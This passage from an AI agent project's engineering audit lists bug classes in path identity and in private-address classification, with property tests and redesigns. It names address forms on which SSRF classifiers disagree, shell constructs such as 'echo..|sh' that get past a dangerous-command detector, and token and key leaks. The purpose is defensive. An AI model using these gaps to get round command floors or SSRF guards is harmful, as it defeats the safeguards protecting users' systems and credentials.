- Lives in: `tools/patch_parser.py:_overlay_key` (line 184); `utils/path_safety.py:validate_within_dir`; `tools/skills_tool_plugin.py:_serve_skill_file`.
- Property test: Hypothesis. Generator: a temp tree with symlinks, hardlinks, `..` through symlinks, case variants, trailing `/`, `~`. Generate path pairs. Assertion: `key(p) == key(q) ⇔ same (st_dev, st_ino)` on that backend, and containment holds iff `realpath` is under the root.
- Formal model candidate: no.
- Counterexample in baseline: suspected. `_overlay_key` is lexical and case-sensitive on POSIX, so on macOS (case-insensitive APFS, local backend) `Foo.txt` and `foo.txt` get two keys for one file, and a two-op V4A patch validates the second op against stale bytes. Not runnable on this Linux host. `validate_within_dir` held for `..`, absolute paths and symlinks in review.
- Design that removes it by construction: ask the backend for file identity (`stat -c %d:%i` in one round trip per patch) and key on (dev, inode). Containment is checked on the backend's realpath at open time (openat-style).

## TS18: Private-address classification has several implementations
- Invariant: one predicate decides "private, internal or metadata" for every URL consumer (SSRF guard, browser hybrid routing, CDP URL scans, redirects, DoH). It treats IPv4-mapped, NAT64, 6to4, bracketed and scheme-relative forms by their embedded target.
- Recurrence: ~62 subjects, 2026-03-23..2026-11-20. 0de19da247 block IPv6 special-use destinations; e20007e4e7 raw CDP URL scan reads bracketed IPv6 and scheme-relative hosts; 500c2b1e46 close SSRF redirect-guard bypass across all httpx download hooks; 7ef04ae7a7 close eval return-value SSRF bypass; 0214858ef5 enforce cloud-metadata floor in hybrid routing; 3e4c138251 block private-page interactions after eval navigation; cdb64a869a reject private IPs in Telegram DoH fallback.
- Root cause pattern: `ipaddress` predicates are re-applied per call site with different subsets (6 files call `.is_private`).
- Lives in: `utils/url_safety.py:_is_blocked_ip`, `:is_safe_url`; `tools/browser_url_policy.py:_private_ip`, `:url_is_private`.
- Property test: Hypothesis differential. Generator: IP literals across all IANA special-purpose registries, embedded forms, and URL spellings (brackets, userinfo, percent-encoding, trailing dot). Assertion: all classifiers agree with one reference table.
- Formal model candidate: no.
- Counterexample in baseline: confirmed divergence, low impact (`url.py`). `_private_ip` (hybrid router) says not-private while `_is_blocked_ip` says blocked for `::ffff:0:127.0.0.1`, `64:ff9b::7f00:1`, `224.0.0.1`, `fec0::1`, `5f00::1`. Those URLs route to the cloud browser, where `is_safe_url` then refuses them. That is a functional misroute, not a bypass.
- Design that removes it by construction: one `classify_address(ip) -> AddressClass` enum in `utils/url_safety`. Routing and blocking are policies over that enum.

## Summary

| class | recurrence (approx) | test tool | counterexample |
|---|---|---|---|
| TS01 detector vs shell semantics | ~219 | Hypothesis (grammar of contexts) | confirmed: `case` arm, launchers, `echo..\|sh`, brace expansion pass the floor |
| TS02 super-linear detection | ~32 | Hypothesis (repeat-unit timing) | confirmed: 4 KB command takes 11.2 s in `detect_hardline_command` |
| TS03 prompt outcome lifecycle | ~59 | Hypothesis RuleBasedStateMachine | none found (not exercised) |
| TS04 shared state-file RMW | ~58 | Hypothesis RuleBasedStateMachine | suspected |
| TS05 patch exact match not verbatim | ~63 | Hypothesis | confirmed: literal `\t` becomes TAB in tab-indented files |
| TS06 arg coercion of valid values | ~19 | Hypothesis | confirmed: `"007"` becomes `7` under `type:[string,integer]` |
| TS07 sanitize/unrename round trip | ~41 | Hypothesis | confirmed: keys inside anyOf/allOf/additionalProperties not mapped back |
| TS08 tools[] byte stability | ~52 | Hypothesis RuleBasedStateMachine | none found (not exercised) |
| TS09 toolset set algebra | ~35 | Hypothesis | none found (static resolver ok) |
| TS10 frontmatter parser divergence | ~47 | Hypothesis differential | confirmed: 9 of 11 inputs diverge across 5 parsers |
| TS11 cap before redact | ~23 | Hypothesis | confirmed: 82 of 83 chars of an sk-ant key leak at the tail cut |
| TS12 child-env credential scrub | ~40 | Hypothesis | confirmed: ANTHROPIC_AUTH_TOKEN reaches terminal children |
| TS13 process tree teardown | ~126 | Hypothesis RuleBasedStateMachine (real procs) | suspected |
| TS14 completion exactly-once | ~60 | Hypothesis RuleBasedStateMachine | none found (not exercised) |
| TS15 MCP connection lifecycle | ~96 | Hypothesis RuleBasedStateMachine | none found (not exercised) |
| TS16 plugin callback isolation | ~45 | Hypothesis | none found (not run) |
| TS17 lexical path identity | ~107 | Hypothesis (temp FS) | suspected (macOS case aliasing) |
| TS18 private-address classifiers | ~62 | Hypothesis differential | confirmed divergence, low impact |

TLA+ candidates: TS03, TS04, TS08, TS13, TS14, TS15.
